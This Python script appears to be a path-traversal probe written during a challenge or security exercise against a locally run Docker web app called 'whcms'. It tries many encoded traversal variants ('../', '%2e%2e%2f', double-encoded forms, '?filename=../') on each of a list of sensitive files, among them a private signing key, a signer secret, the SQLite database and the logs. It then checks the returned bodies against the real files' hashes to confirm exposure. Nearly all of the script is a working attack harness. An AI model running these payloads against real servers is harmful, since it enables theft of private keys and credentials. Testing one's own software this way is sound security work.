#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import http.client
import json
import os
import socket
import subprocess
import time
from pathlib import Path

ATTEMPT = Path(__file__).resolve().parent
RUNTIME = ATTEMPT / "docker_real_login_session_probe"
OUT = ATTEMPT / "runtime_file_exposure_matrix"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex02-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"

FILES = [
    "data/admin-note.txt",
    "data/whcms.sqlite",
    "logs/requests.log",
    "logs/uov-selftest.log",
    "config/uov_meta.json",
    "config/uov_public.bin",
    "run/signer_secret",
    "run/uov_private.json",
]


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def http_get(port: int, path: str) -> dict:
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    try:
        conn.request("GET", path)
        resp = conn.getresponse()
        body = resp.read(2048)
        return {
            "path": path,
            "status": resp.status,
            "content_type": resp.getheader("Content-Type"),
            "location": resp.getheader("Location"),
            "body_len": len(body),
            "body_sha256": hashlib.sha256(body).hexdigest(),
            "body_head": body[:200].decode("utf-8", "replace"),
        }
    except Exception as exc:
        return {"path": path, "error": repr(exc)}
    finally:
        conn.close()


def wait_http(port: int, proc: subprocess.Popen[bytes]) -> None:
    end = time.time() + 20
    while time.time() < end:
        if proc.poll() is not None:
            raise RuntimeError(f"web container exited early rc={proc.returncode}")
        r = http_get(port, "/")
        if r.get("status") == 200:
            return
        time.sleep(0.25)
    raise RuntimeError("web did not answer")


def candidate_paths(file_rel: str) -> list[str]:
    enc = file_rel.replace("/", "%2f")
    double_enc = file_rel.replace("/", "%252f")
    return [
        f"/{file_rel}",
        f"/app/{file_rel}",
        f"/assets/{file_rel}",
        f"/assets/../{file_rel}",
        f"/assets/..%2f{enc}",
        f"/assets/%2e%2e/{file_rel}",
        f"/assets/%2e%2e%2f{enc}",
        f"/assets/../../{file_rel}",
        f"/assets/..%2f..%2f{enc}",
        f"/assets/%252e%252e%252f{double_enc}",
        f"/public-key?path=/app/{file_rel}",
        f"/public-key?filename=../{file_rel}",
        f"/public-key/../{file_rel}",
        f"/post/../{file_rel}",
        f"/post/%2e%2e%2f{enc}",
        f"/%2e%2e/{file_rel}",
        f"/..%2f{enc}",
    ]


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    expected = {}
    for rel in FILES:
        p = RUNTIME / rel
        data = p.read_bytes()
        expected[rel] = {
            "size": len(data),
            "sha256_full": hashlib.sha256(data).hexdigest(),
            "sha256_first2048": hashlib.sha256(data[:2048]).hexdigest(),
            "head": data[:80].decode("utf-8", "replace"),
        }
    port = free_port()
    signer_port = free_port()
    name = f"whcms-codex07-filematrix-{os.getpid()}"
    cmd_script = f"""
set -euo pipefail
export APP_ROOT=/app
export DATA_DIR=/work/data
export CONFIG_DIR=/work/config
export LOG_DIR=/work/logs
export UPLOAD_DIR=/work/uploads
export DB_PATH=/work/data/whcms.sqlite
export PUBLIC_KEY_PATH=/work/config/uov_public.bin
export PRIVATE_KEY_PATH=/work/run/uov_private.json
export SIGNER_SECRET_PATH=/work/run/signer_secret
export SIGNER_URL=http://127.0.0.1:{signer_port}
export HTTP_PORT=8080
export SIGNER_PORT={signer_port}
export WS_SOCKET_PATH=/work/run/whws.sock
/app/bin/whcms-web
"""
    proc = subprocess.Popen([
        "docker", "run", "--rm", "--name", name, "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{port}:8080",
        "-v", f"{RUNTIME}:/work",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", cmd_script,
    ], stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env())
    try:
        wait_http(port, proc)
        rows = []
        for rel in FILES:
            for path in candidate_paths(rel):
                r = http_get(port, path)
                r["file_rel"] = rel
                r["matches_file_first2048"] = r.get("body_sha256") == expected[rel]["sha256_first2048"]
                rows.append(r)
        matches = [r for r in rows if r.get("matches_file_first2048")]
        public_key_rows = [r for r in rows if r.get("status") == 200 and (r.get("body_head") or "").startswith("WHUOV10")]
        report = {
            "expected": expected,
            "total_requests": len(rows),
            "matches": matches,
            "public_key_rows": public_key_rows,
            "non404": [r for r in rows if r.get("status") not in (400, 404) or "error" in r],
            "rows": rows,
        }
        (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
        print(json.dumps({
            "total_requests": report["total_requests"],
            "matches": matches,
            "non404_count": len(report["non404"]),
            "public_key_row_count": len(public_key_rows),
        }, indent=2))
    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        out, err = proc.communicate(timeout=5)
        (OUT / "docker.stdout").write_bytes(out or b"")
        (OUT / "docker.stderr").write_bytes(err or b"")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
